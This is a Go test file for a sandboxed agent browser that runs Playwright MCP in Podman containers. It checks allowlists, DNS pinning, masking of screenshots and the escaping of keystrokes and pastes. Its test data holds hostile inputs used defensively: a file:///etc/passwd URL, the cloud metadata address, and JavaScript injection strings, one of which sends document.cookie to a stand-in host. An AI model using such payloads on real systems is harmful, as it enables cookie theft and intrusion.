package reed_test

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"image"
	"image/color"
	"image/draw"
	"image/jpeg"
	"image/png"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/heedle-ai/reed"
)

// TestInv_ActCommandLines: an act session's container has browse's
// options and label of its own, its Node idle; Playwright MCP runs with
// exactly the flags the design names (headless, a fresh in-memory
// profile, the image's Chromium, the allowlist as a second check, no
// page-registered tools, its files in /tmp); its Chromium starts with
// browse's very allowlist switches and no DevTools port or profile; and
// downloads are refused. (Roadmap 9.5.)
func TestInv_ActCommandLines(t *testing.T) {
	b := reed.Browser{Image: img, Network: "net1"}
	if got, want := strings.Join(b.ActArgv("reed-act-x"), " "), "run -d --rm --name reed-act-x --label reed.act --pull=never --cap-drop=all --security-opt=no-new-privileges --pids-limit=512 --memory=1g --http-proxy=false --log-driver=none --network=net1 --label heedle.kind=act "+img+" -e setInterval(() => {}, 1 << 30)"; got != want {
		t.Errorf("container:\n got  %s\n want %s", got, want)
	}
	allowed := []string{"cdn.example.org", "forms.example.org"}
	if got := reed.Origins(allowed); got != "cdn.example.org;http://cdn.example.org:*;https://cdn.example.org:*;forms.example.org;http://forms.example.org:*;https://forms.example.org:*" {
		t.Errorf("origins: %s", got)
	}
	launch := reed.LaunchArgs(allowed, map[string]string{"cdn.example.org": "203.0.113.7"})
	browse := reed.ChromiumFlags(allowed, map[string]string{"cdn.example.org": "203.0.113.7"})
	for _, f := range browse {
		shared := strings.HasPrefix(f, "--proxy") || strings.HasPrefix(f, "--host-resolver-rules=") || strings.HasPrefix(f, "--force-webrtc")
		if in := contains(launch, f); shared && !in {
			t.Errorf("act's browser lacks browse's %s", f)
		}
	}
	if !contains(launch, "--site-per-process") {
		t.Error("act's browser doesn't keep each site's frames in a process of their own")
	}
	for _, f := range launch {
		if strings.HasPrefix(f, "--remote-debugging") || strings.HasPrefix(f, "--user-data-dir") || f == "--headless" || !strings.HasPrefix(f, "--") {
			t.Errorf("act's launch arguments carry %s", f)
		}
	}
	cfg, _ := json.Marshal(reed.PlaywrightConfig(allowed, nil))
	var c struct {
		Browser struct {
			LaunchOptions  struct{ Args []string }
			ContextOptions map[string]any
			InitPage       []string
		}
	}
	json.Unmarshal(cfg, &c)
	// Roadmap 9.7: every page holds form sends, and no service worker
	// sends what a route can't see.
	if c.Browser.ContextOptions["acceptDownloads"] != false || c.Browser.ContextOptions["serviceWorkers"] != "block" ||
		strings.Join(c.Browser.InitPage, " ") != reed.ActHold || strings.Join(c.Browser.LaunchOptions.Args, " ") != strings.Join(reed.LaunchArgs(allowed, nil), " ") {
		t.Errorf("config: %s", cfg)
	}
}

func contains(xs []string, x string) bool {
	for _, y := range xs {
		if y == x {
			return true
		}
	}
	return false
}

// TestInv_ActMCPCommandLine: Playwright MCP runs in the session with
// exactly these arguments, which TestContainer_ActServerIsPinned also
// reads back from the running process. (Roadmap 9.5.)
func TestInv_ActMCPCommandLine(t *testing.T) {
	defer reed.SetLookupIP(publicDNS)()
	dir := t.TempDir()
	podman := fakePodman(t, dir, "")
	s, err := reed.Browser{Podman: podman, Image: img}.Start(context.Background(), reed.Visit{URL: "https://forms.example.org/volunteer", Allow: []string{"cdn.example.org"}})
	if err != nil {
		t.Fatal(err)
	}
	defer s.Close()
	argv := s.MCPArgv()
	if len(argv) < 3 || argv[0] != "exec" || argv[1] != "-i" || !strings.HasPrefix(argv[2], "reed-act-") {
		t.Fatalf("argv: %q", argv)
	}
	want := "/node/bin/node /mcp/node_modules/@playwright/mcp/cli.js --headless --isolated --executable-path /browser/chromium --allowed-origins " +
		reed.Origins([]string{"cdn.example.org", "forms.example.org"}) + " --no-webmcp --config /tmp/act/config.json --output-dir /tmp/act --viewport-size 1280x800"
	if got := strings.Join(argv[3:], " "); got != want {
		t.Errorf("Playwright MCP:\n got  %s\n want %s", got, want)
	}
	// Nothing of the session is saved (no --save-session, --save-trace or
	// --save-video), and its standard error goes nowhere (review 52).
	if strings.Contains(strings.Join(argv, " "), "--save") {
		t.Errorf("Playwright MCP saves: %q", argv)
	}
	if cmd := s.Command(context.Background()); cmd.Path != podman || strings.Join(cmd.Args[1:], " ") != strings.Join(argv, " ") || cmd.Stderr != nil {
		t.Errorf("command: %v", cmd.Args)
	}
}

// fakePodman writes a podman that logs its arguments and answers ps with
// psJSON, and returns its path.
func fakePodman(t *testing.T, dir, psJSON string) string {
	t.Helper()
	p := filepath.Join(dir, "podman")
	script := "#!/bin/sh\necho \"$@\" >> " + filepath.Join(dir, "log") + "\ncat >> " + filepath.Join(dir, "stdin") + "\ncase \"$1\" in ps) printf '%s' '" + psJSON + "' ;; esac\n"
	if psJSON == "" {
		script = strings.Replace(script, "printf '%s' ''", "printf '[]'", 1)
	}
	if err := os.WriteFile(p, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	return p
}

// TestInv_ActSessionsAreSweptOnTheirOwn: Start removes act containers
// left over from a worker that died (labelled reed.act, older than
// StaleActAfter) and only those; browse's Sweep looks only at visits, so
// a session working for longer than a visit may last is never removed.
// Close removes the container. (Roadmap 9.5.)
func TestInv_ActSessionsAreSweptOnTheirOwn(t *testing.T) {
	defer reed.SetLookupIP(publicDNS)()
	dir := t.TempDir()
	old := `[{"Id":"stale1","Created":1}]`
	podman := fakePodman(t, dir, old)
	s, err := reed.Browser{Podman: podman, Image: img}.Start(context.Background(), reed.Visit{URL: "https://forms.example.org/"})
	if err != nil {
		t.Fatal(err)
	}
	s.Close()
	s.Close() // once
	log, _ := os.ReadFile(filepath.Join(dir, "log"))
	lines := strings.Split(strings.TrimSpace(string(log)), "\n")
	if len(lines) != 5 || lines[0] != "ps -a --filter label=reed.act --format json" || lines[1] != "rm -f -t 0 stale1" ||
		!strings.HasPrefix(lines[2], "run -d --rm --name reed-act-") || !strings.HasPrefix(lines[3], "exec -i reed-act-") ||
		!strings.HasPrefix(lines[4], "rm -f -t 0 reed-act-") {
		t.Errorf("podman calls:\n%s", log)
	}
	if !strings.Contains(lines[3], "/node/bin/node -e ") || !strings.HasSuffix(lines[3], " /tmp/act /tmp/act-hold") {
		t.Errorf("the configuration is written as: %s", lines[3])
	}
	// Its files: the configuration and the hold (roadmap 9.7), each at a
	// path of reed's, never one a program names.
	var files map[string]string
	b, _ := os.ReadFile(filepath.Join(dir, "stdin"))
	// The hold sits apart from where Playwright MCP writes, read-only
	// (review 41).
	if strings.HasPrefix(reed.ActHold, reed.ActDir+"/") || strings.HasPrefix(reed.ActSendFreely, reed.ActDir+"/") ||
		!strings.Contains(lines[3], "0o444") || !strings.Contains(lines[3], "0o555") {
		t.Errorf("the hold's files can be written where Playwright MCP writes: %s, %s; %s", reed.ActHold, reed.ActSendFreely, lines[3])
	}
	if json.Unmarshal(b, &files) != nil || files[reed.ActHold] != reed.HoldJS || !strings.Contains(files[reed.ActConfig], reed.ActHold) || len(files) != 2 {
		t.Errorf("files written: %s", b)
	}
}

// TestInv_StartChecksAsOpenDoes: a session's visit, image and resolve
// map are checked as a visit's are, before anything runs. (Roadmap 9.5.)
func TestInv_StartChecksAsOpenDoes(t *testing.T) {
	defer reed.SetLookupIP(publicDNS)()
	dir := t.TempDir()
	podman := fakePodman(t, dir, "")
	for _, c := range []struct {
		b    reed.Browser
		v    reed.Visit
		want error
	}{
		{reed.Browser{Podman: podman}, reed.Visit{URL: "https://a.example/"}, reed.ErrSetup},
		{reed.Browser{Podman: podman, Image: "reed-browser-agent:latest"}, reed.Visit{URL: "https://a.example/"}, reed.ErrInvalid},
		{reed.Browser{Podman: podman, Image: img}, reed.Visit{URL: "file:///etc/passwd"}, reed.ErrInvalid},
		{reed.Browser{Podman: podman, Image: img}, reed.Visit{URL: "http://127.0.0.1/"}, reed.ErrInvalid},
		{reed.Browser{Podman: podman, Image: img}, reed.Visit{URL: "https://a.example/", Allow: []string{"*.example"}}, reed.ErrInvalid},
		{reed.Browser{Podman: podman, Image: img, Resolve: map[string]string{"a.example": "169.254.169.254"}}, reed.Visit{URL: "https://a.example/"}, reed.ErrInvalid},
	} {
		if _, err := c.b.Start(context.Background(), c.v); !errors.Is(err, c.want) {
			t.Errorf("%+v %+v: %v, want %v", c.b, c.v, err, c.want)
		}
	}
	if b, _ := os.ReadFile(filepath.Join(dir, "log")); len(b) != 0 {
		t.Errorf("podman ran: %s", b)
	}
}

// TestInv_FramesAreSmall: a screenshot becomes a frame like browse's
// live frames (at most FrameWidth wide, JPEG at FrameQuality), whether
// Playwright sent a PNG or a JPEG; anything else, or anything too large
// to decode cheaply, is refused. (Roadmap 9.5.)
func TestInv_FramesAreSmall(t *testing.T) {
	shot := image.NewRGBA(image.Rect(0, 0, reed.Width, reed.Height))
	var p, j bytes.Buffer
	png.Encode(&p, shot)
	jpeg.Encode(&j, shot, nil)
	for _, in := range [][]byte{p.Bytes(), j.Bytes()} {
		f, err := reed.FrameOf("https://forms.example.org/"+strings.Repeat("x", reed.MaxURL), in)
		if err != nil {
			t.Fatal(err)
		}
		cfg, format, err := image.DecodeConfig(bytes.NewReader(f.JPEG))
		if err != nil || format != "jpeg" || cfg.Width != reed.FrameWidth || cfg.Height != reed.Height/2 || len(f.URL) != reed.MaxURL {
			t.Errorf("frame: %v %s %dx%d url %d", err, format, cfg.Width, cfg.Height, len(f.URL))
		}
	}
	var huge bytes.Buffer
	png.Encode(&huge, image.NewGray(image.Rect(0, 0, 5000, 5000)))
	for name, bad := range map[string][]byte{"text": []byte("<html>"), "too many pixels": huge.Bytes(), "too many bytes": make([]byte, reed.MaxScreenshot+1)} {
		if _, err := reed.FrameOf("u", bad); !errors.Is(err, reed.ErrInvalid) {
			t.Errorf("%s: %v", name, err)
		}
	}
}

// TestInv_BuildImageAgentMode: with BUILD_IMAGE_NODE and BUILD_IMAGE_MCP,
// build-image.sh puts Node and Playwright MCP beside the browser, with
// Node's libraries, labels both versions, starts Node, and names the
// browser /browser/chromium; it refuses a Node or MCP folder that isn't
// one. (Roadmap 9.5.)
func TestInv_BuildImageAgentMode(t *testing.T) {
	if runtime.GOOS != "linux" {
		return // build-image.sh copies a Linux browser and its libraries
	}
	dir := t.TempDir()
	browser, bin, node, mcp := filepath.Join(dir, "browser"), filepath.Join(dir, "bin"), filepath.Join(dir, "node"), filepath.Join(dir, "mcp")
	for _, d := range []string{browser, bin, filepath.Join(node, "bin"), filepath.Join(mcp, "node_modules", "@playwright", "mcp")} {
		os.MkdirAll(d, 0o755)
	}
	src := filepath.Join(dir, "fake.go")
	os.WriteFile(src, []byte("package main\nimport \"fmt\"\nfunc main() { fmt.Println(`v22.0.0`) }\n"), 0o644)
	build := exec.Command("go", "build", "-o", filepath.Join(browser, "chrome"), src)
	build.Env = append(os.Environ(), "CGO_ENABLED=0")
	if out, err := build.CombinedOutput(); err != nil {
		t.Fatalf("go build: %v\n%s", err, out)
	}
	exe, _ := os.ReadFile(filepath.Join(browser, "chrome"))
	os.WriteFile(filepath.Join(browser, "icudtl.dat"), nil, 0o644)
	os.WriteFile(filepath.Join(browser, "resources.pak"), nil, 0o644)
	os.WriteFile(filepath.Join(bin, "socat"), exe, 0o755)
	os.WriteFile(filepath.Join(node, "bin", "node"), exe, 0o755)
	os.WriteFile(filepath.Join(mcp, "node_modules", "@playwright", "mcp", "cli.js"), nil, 0o644)
	os.WriteFile(filepath.Join(mcp, "node_modules", "@playwright", "mcp", "package.json"), []byte("{\n  \"name\": \"@playwright/mcp\",\n  \"version\": \"0.0.84\"\n}\n"), 0o644)
	env := append(os.Environ(), "PATH="+bin+string(os.PathListSeparator)+os.Getenv("PATH"))

	ctx := filepath.Join(dir, "context")
	os.Mkdir(ctx, 0o755)
	cmd := exec.Command("bash", "scripts/build-image.sh", filepath.Join(browser, "chrome"))
	cmd.Env = append(env, "BUILD_IMAGE_CONTEXT="+ctx, "BUILD_IMAGE_NODE="+node, "BUILD_IMAGE_MCP="+mcp)
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("agent mode: %v\n%s", err, out)
	}
	cf, _ := os.ReadFile(filepath.Join(ctx, "Containerfile"))
	for _, want := range []string{`LABEL reed.node="v22.0.0"`, `LABEL reed.mcp="0.0.84"`, `ENTRYPOINT ["/node/bin/node"]`} {
		if !strings.Contains(string(cf), want) {
			t.Errorf("Containerfile lacks %s:\n%s", want, cf)
		}
	}
	for _, f := range []string{"node/bin/node", "mcp/node_modules/@playwright/mcp/cli.js", "browser/chromium"} {
		if _, err := os.Stat(filepath.Join(ctx, "rootfs", f)); err != nil {
			t.Errorf("rootfs lacks %s: %v", f, err)
		}
	}
	for _, bad := range [][2]string{{dir, mcp}, {node, dir}} {
		c2 := filepath.Join(dir, "c2")
		os.RemoveAll(c2)
		os.Mkdir(c2, 0o755)
		cmd := exec.Command("bash", "scripts/build-image.sh", filepath.Join(browser, "chrome"))
		cmd.Env = append(env, "BUILD_IMAGE_CONTEXT="+c2, "BUILD_IMAGE_NODE="+bad[0], "BUILD_IMAGE_MCP="+bad[1])
		if b, err := cmd.CombinedOutput(); err == nil || !strings.Contains(string(b), "has no") {
			t.Errorf("node %s mcp %s: %v\n%s", bad[0], bad[1], err, b)
		}
	}
}

// publicDNS answers every name with a public address (TEST-NET-3).
func publicDNS(context.Context, string) ([]net.IPAddr, error) {
	return []net.IPAddr{{IP: net.ParseIP("203.0.113.10")}}, nil
}

// TestInv_ActPinsPublicAddresses: on Podman's default network, an act
// session resolves each allowed name when it starts and pins the browser
// to that address; a name that resolves to this machine, a private
// network, link-local (a cloud's metadata service) or nothing, or an
// allowed address that isn't public, is refused before anything runs. On
// a network named for internal hosts, names are left to it, as browse
// leaves them. (Review 39: DNS could point an allowed name inward, and
// act can send what it reads.)
func TestInv_ActPinsPublicAddresses(t *testing.T) {
	dns := map[string][]string{"forms.example.org": {"203.0.113.10", "2001:db8::1"}, "cdn.example.org": {"203.0.113.11"},
		"inside.example.org": {"10.0.0.5"}, "meta.example.org": {"203.0.113.12", "169.254.169.254"}, "home.example.org": {"127.0.0.1"}, "v6.example.org": {"fd00::1"}}
	defer reed.SetLookupIP(func(_ context.Context, h string) ([]net.IPAddr, error) {
		var out []net.IPAddr
		for _, a := range dns[h] {
			out = append(out, net.IPAddr{IP: net.ParseIP(a)})
		}
		if out == nil {
			return nil, errors.New("no such host")
		}
		return out, nil
	})()
	dir := t.TempDir()
	podman := fakePodman(t, dir, "")
	s, err := reed.Browser{Podman: podman, Image: img}.Start(context.Background(), reed.Visit{URL: "https://forms.example.org/", Allow: []string{"cdn.example.org"}})
	if err != nil {
		t.Fatal(err)
	}
	s.Close()
	cfg, _ := os.ReadFile(filepath.Join(dir, "stdin"))
	if !strings.Contains(string(cfg), "MAP cdn.example.org 203.0.113.11, MAP forms.example.org 203.0.113.10, MAP * ~NOTFOUND") || strings.Contains(string(cfg), "EXCLUDE") {
		t.Errorf("the browser isn't pinned: %s", cfg)
	}
	for _, v := range []reed.Visit{{URL: "https://inside.example.org/"}, {URL: "https://forms.example.org/", Allow: []string{"meta.example.org"}},
		{URL: "https://home.example.org/"}, {URL: "https://v6.example.org/"}, {URL: "http://10.1.2.3/"}, {URL: "https://forms.example.org/", Allow: []string{"192.168.1.1"}}} {
		if _, err := (reed.Browser{Podman: podman, Image: img}).Start(context.Background(), v); !errors.Is(err, reed.ErrInvalid) {
			t.Errorf("%+v: %v", v, err)
		}
	}
	if _, err := (reed.Browser{Podman: podman, Image: img}).Start(context.Background(), reed.Visit{URL: "https://nowhere.example.org/"}); err == nil {
		t.Error("a name that doesn't resolve started")
	}
	// A named network: left to it, unpinned.
	os.Remove(filepath.Join(dir, "stdin"))
	s, err = reed.Browser{Podman: podman, Image: img, Network: "internal"}.Start(context.Background(), reed.Visit{URL: "https://inside.example.org/"})
	if err != nil {
		t.Fatal(err)
	}
	s.Close()
	if cfg, _ := os.ReadFile(filepath.Join(dir, "stdin")); !strings.Contains(string(cfg), "EXCLUDE inside.example.org") {
		t.Errorf("on a named network: %s", cfg)
	}
}

// TestInv_ActSessionsEndWithClose: Playwright MCP, started with Command,
// is stopped when the session closes (or SessionTimeout passes), whatever
// the context it was started with. (Review 39: the bound was declared but
// never applied.)
func TestInv_ActSessionsEndWithClose(t *testing.T) {
	defer reed.SetLookupIP(publicDNS)()
	podman := fakePodman(t, t.TempDir(), "")
	s, err := reed.Browser{Podman: podman, Image: img}.Start(context.Background(), reed.Visit{URL: "https://forms.example.org/"})
	if err != nil {
		t.Fatal(err)
	}
	cmd := s.Command(context.Background())
	r, w, _ := os.Pipe() // standard input that never ends: the fake waits on it
	defer w.Close()
	cmd.Stdin = r
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	done := make(chan error, 1)
	go func() { done <- cmd.Wait() }()
	s.Close()
	select {
	case <-done:
	case <-time.After(10 * time.Second):
		cmd.Process.Kill()
		t.Fatal("Playwright MCP kept running after the session closed")
	}
}

// TestInv_ActBrowserOutlastsTheStep: an act session's browser outlasts an
// act step waiting on every send it may (pirn: a 10-minute budget, up to
// 5 sends each waiting up to 30 minutes, and 5 minutes' grace), on every
// hand-over it may ask for (3, review 52) and on every time the person may
// take the wheel themselves (3, roadmap 12.3), and a running session is
// never swept. (Review 41.)
func TestInv_ActBrowserOutlastsTheStep(t *testing.T) {
	if step := 10*time.Minute + (5+3+3)*30*time.Minute + 5*time.Minute; reed.SessionTimeout <= step || reed.StaleActAfter <= reed.SessionTimeout {
		t.Errorf("SessionTimeout %v, StaleActAfter %v, a step up to %v", reed.SessionTimeout, reed.StaleActAfter, step)
	}
}

// TestInv_ProfileGoesOnStandardInput: the person's details reach a
// session's container only on standard input, never on a command line a
// process listing shows: Playwright MCP's configuration with each value
// as the secret of its placeholder, and the values for frames to mask,
// read-only beside the hold. (Roadmap 9.8.)
func TestInv_ProfileGoesOnStandardInput(t *testing.T) {
	defer reed.SetLookupIP(publicDNS)()
	dir := t.TempDir()
	s, err := reed.Browser{Podman: fakePodman(t, dir, ""), Image: img}.Start(context.Background(), reed.Visit{URL: "https://forms.example.org/"})
	if err != nil {
		t.Fatal(err)
	}
	defer s.Close()
	if err := s.UseProfile(context.Background(), map[string]string{"⟨name⟩": "Ada Lovelace", "⟨email⟩": "ada@example.org", "⟨address⟩": "Flat 2 & 3 <B>"}); err != nil {
		t.Fatal(err)
	}
	log, _ := os.ReadFile(filepath.Join(dir, "log"))
	if strings.Contains(string(log), "Ada") || strings.Contains(string(log), "ada@") {
		t.Errorf("a value on a command line:\n%s", log)
	}
	var files map[string]string
	b, _ := os.ReadFile(filepath.Join(dir, "stdin"))
	dec := json.NewDecoder(bytes.NewReader(b)) // Start's files, then UseProfile's
	dec.Decode(&files)
	if dec.Decode(&files) != nil || files[reed.ActProfile] != `["Ada Lovelace","Flat 2 & 3 <B>","ada@example.org"]` ||
		!strings.Contains(files[reed.ActConfig], `"secrets":{"⟨address⟩":"Flat 2 & 3 <B>","⟨email⟩":"ada@example.org","⟨name⟩":"Ada Lovelace"}`) || !strings.HasPrefix(reed.ActProfile, reed.ActHoldDir+"/") {
		t.Errorf("files written: %s", b)
	}
}

// TestInv_PersonInputIsOnlyKeysAndClicks: what a person's driving can
// send the browser is a click on the page or one key: a named key, or one
// printable character, which reaches the page's script only as a string
// literal; anything else is refused (roadmap 9.10).
func TestInv_PersonInputIsOnlyKeysAndClicks(t *testing.T) {
	for _, k := range []string{"a", "Z", "é", "@", "+", " ", "\"", "Enter", "Tab", "Shift+Tab", "Backspace", "ArrowLeft"} {
		js, err := reed.KeyJS(k)
		if err != nil || !reed.IsKey(k) {
			t.Errorf("%q refused: %v", k, err)
		}
		lit, _ := json.Marshal(k)
		if !strings.Contains(js, "("+string(lit)+")") {
			t.Errorf("%q not a literal: %s", k, js)
		}
	}
	for _, k := range []string{"", "ab", "Control+a", "Meta+v", "\n", "\t", "\x00", "a\");fetch(\"x", "enter"} {
		if _, err := reed.KeyJS(k); !errors.Is(err, reed.ErrInvalid) || reed.IsKey(k) {
			t.Errorf("%q accepted", k)
		}
	}
	if js, err := reed.ClickJS(10, 20); err != nil || !strings.Contains(js, "page.mouse.click(10, 20)") {
		t.Errorf("%s %v", js, err)
	}
	for _, xy := range [][2]int{{-1, 0}, {0, -1}, {reed.Width, 0}, {0, reed.Height}} {
		if _, err := reed.ClickJS(xy[0], xy[1]); !errors.Is(err, reed.ErrInvalid) {
			t.Errorf("%v accepted", xy)
		}
	}
	for _, js := range []string{reed.PersonJS, reed.PersonDoneJS} {
		if !strings.Contains(js, "__heedleHold") {
			t.Errorf("not the hold's: %s", js)
		}
	}
	if !strings.Contains(reed.HoldJS, "hold.person") || !strings.Contains(reed.ShotJSFor(0), `input[type="password" i], [data-heedle-typed]`) {
		t.Error("the hold or the mask doesn't know the person")
	}
}

// TestInv_PersonScrollsAndPastes: a person's turn of the mouse wheel is
// two whole numbers at a point on the page, within MaxScroll; what they
// paste is 1 to MaxPaste bytes of printable text or new lines, reaching
// the page's script only as a string literal, inserted as an input event
// with no key pressed, into a field that takes text and is marked first,
// as a key that edits marks it. Neither opens the hold: what a page sends
// when scrolled or pasted into is held. Anything else is refused.
// (Roadmap 12.3.)
func TestInv_PersonScrollsAndPastes(t *testing.T) {
	js, err := reed.ScrollJS(10, 20, -30, 400)
	if err != nil || !strings.Contains(js, "page.mouse.move(10, 20); await page.mouse.wheel(-30, 400)") || !strings.Contains(js, "__heedleHold") {
		t.Errorf("%s %v", js, err)
	}
	for _, s := range [][4]int{{-1, 0, 0, 10}, {0, -1, 0, 10}, {reed.Width, 0, 0, 10}, {0, reed.Height, 0, 10}, {1, 1, 0, 0}, {1, 1, reed.MaxScroll + 1, 0}, {1, 1, 0, -reed.MaxScroll - 1}} {
		if _, err := reed.ScrollJS(s[0], s[1], s[2], s[3]); !errors.Is(err, reed.ErrInvalid) {
			t.Errorf("a scroll of %v accepted", s)
		}
	}
	for _, text := range []string{"a", "s3cret", "two\nlines", "é ü", "12\u00a0Rua Augusta", `");fetch("https://x.example/"+document.cookie);("`, "${x}`", strings.Repeat("a", reed.MaxPaste)} {
		js, err := reed.PasteJS(text)
		lit, _ := json.Marshal(text)
		if err != nil || !reed.IsPaste(text) {
			t.Fatalf("%q refused: %v", text, err)
		}
		// The text is there once, as a JSON string literal, the one
		// argument of insertText.
		if strings.Count(js, "page.keyboard.insertText(") != 1 || !strings.Contains(js, "page.keyboard.insertText("+strings.ReplaceAll(strings.ReplaceAll(strings.ReplaceAll(string(lit), `\u003c`, "<"), `\u003e`, ">"), `\u0026`, "&")+");") {
			t.Errorf("%q isn't a literal: %.300s", text, js)
		}
		if !strings.Contains(js, "before = await field(true)") || !strings.Contains(js, "if (!before || !before.text) throw") || strings.Index(js, "field(true)") > strings.Index(js, "insertText(") {
			t.Errorf("the field isn't marked before the paste: %.300s", js)
		}
	}
	for _, text := range []string{"", strings.Repeat("a", reed.MaxPaste+1), "a\tb", "a\rb", "\x00", "a\x1bb", "\xff", "a\u2028b"} {
		if _, err := reed.PasteJS(text); !errors.Is(err, reed.ErrInvalid) || reed.IsPaste(text) {
			t.Errorf("%q accepted", text)
		}
	}
	// Neither opens the way, presses a key or clicks.
	paste, _ := reed.PasteJS("x")
	scroll, _ := reed.ScrollJS(1, 1, 0, 10)
	for _, js := range []string{paste, scroll} {
		for _, bad := range []string{"h.person = Date.now()", ".press(", ".click(", "keyboard.type(", "h.open"} {
			if strings.Contains(js, bad) {
				t.Errorf("%q in %.200s", bad, js)
			}
		}
	}
}

// TestInv_CodeFieldIsReadOutsideThePage: the script that says whether a
// page shows a field for a one-time code reads every frame in an isolated
// world (worldsJS's inWorlds), as masking does, and never runs anything in
// the page's own script; it changes nothing in the page or the hold, and
// answers only yes or no, so all it can do is have a step pause (roadmap
// 12.3).
func TestInv_CodeFieldIsReadOutsideThePage(t *testing.T) {
	js := reed.CodeFieldJS
	if !strings.Contains(js, "inWorlds(page, probe, null, false)") || !strings.Contains(js, "Page.createIsolatedWorld") || !strings.Contains(js, `one-time-code`) {
		t.Fatalf("not read in an isolated world of every frame: %s", js)
	}
	rule := js[strings.Index(js, "const probe = (() => {"):]
	for _, bad := range []string{"page.evaluate", ".evaluate(", "addInitScript", "exposeFunction", "__heedleHold", "setAttribute", ".click(", "keyboard", "mouse", ".fill(", "route(", "fetch("} {
		if strings.Contains(rule, bad) {
			t.Errorf("the rule's script has %q: it may only read", bad)
		}
	}
	if !strings.HasSuffix(strings.TrimSpace(rule), `? "yes" : "no"; }`) {
		t.Errorf("it answers more than yes or no: %s", rule)
	}
}

// TestInv_ShotOfPaintsEveryBox: ShotOf paints every box a ShotJSFor call
// names over its screenshot, a little larger than the box, and nothing
// else; an answer that isn't a screenshot with its boxes, or names too
// many, is an error, never an unmasked image (review 52).
func TestInv_ShotOfPaintsEveryBox(t *testing.T) {
	src := image.NewRGBA(image.Rect(0, 0, 200, 100))
	draw.Draw(src, src.Bounds(), image.White, image.Point{}, draw.Src)
	var b bytes.Buffer
	jpeg.Encode(&b, src, &jpeg.Options{Quality: 95})
	answer := func(rects any) string {
		j, _ := json.Marshal(map[string]any{"image": base64.StdEncoding.EncodeToString(b.Bytes()), "rects": rects})
		return "### Result\n" + string(j) + "\n### Ran Playwright code\n"
	}
	out, err := reed.ShotOf(answer([][4]float64{{20, 20, 40, 10}, {150.5, 80, 10, 10}}))
	if err != nil {
		t.Fatal(err)
	}
	pic, err := jpeg.Decode(bytes.NewReader(out))
	if err != nil {
		t.Fatal(err)
	}
	grey := func(x, y int) bool {
		c := color.RGBAModel.Convert(pic.At(x, y)).(color.RGBA)
		return c.R > 0x50 && c.R < 0x66 && c.B > 0x60 && c.B < 0x76
	}
	for _, p := range [][2]int{{21, 21}, {59, 29}, {18, 24}, {155, 85}, {161, 91}} {
		if !grey(p[0], p[1]) {
			t.Errorf("%v isn't masked", p)
		}
	}
	for _, p := range [][2]int{{5, 5}, {100, 50}, {70, 25}} {
		if grey(p[0], p[1]) {
			t.Errorf("%v is masked", p)
		}
	}
	for name, bad := range map[string]string{
		"no boxes":      strings.Replace(answer(nil), `"rects":null`, `"x":1`, 1),
		"too many":      answer(make([][4]float64, reed.MaxMaskRects+1)),
		"not an image":  "### Result\n{\"image\":\"aGVsbG8=\",\"rects\":[]}\n",
		"a bare string": "### Result\n\"" + base64.StdEncoding.EncodeToString(b.Bytes()) + "\"\n",
	} {
		if _, err := reed.ShotOf(bad); err == nil {
			t.Errorf("%s: no error", name)
		}
	}
}
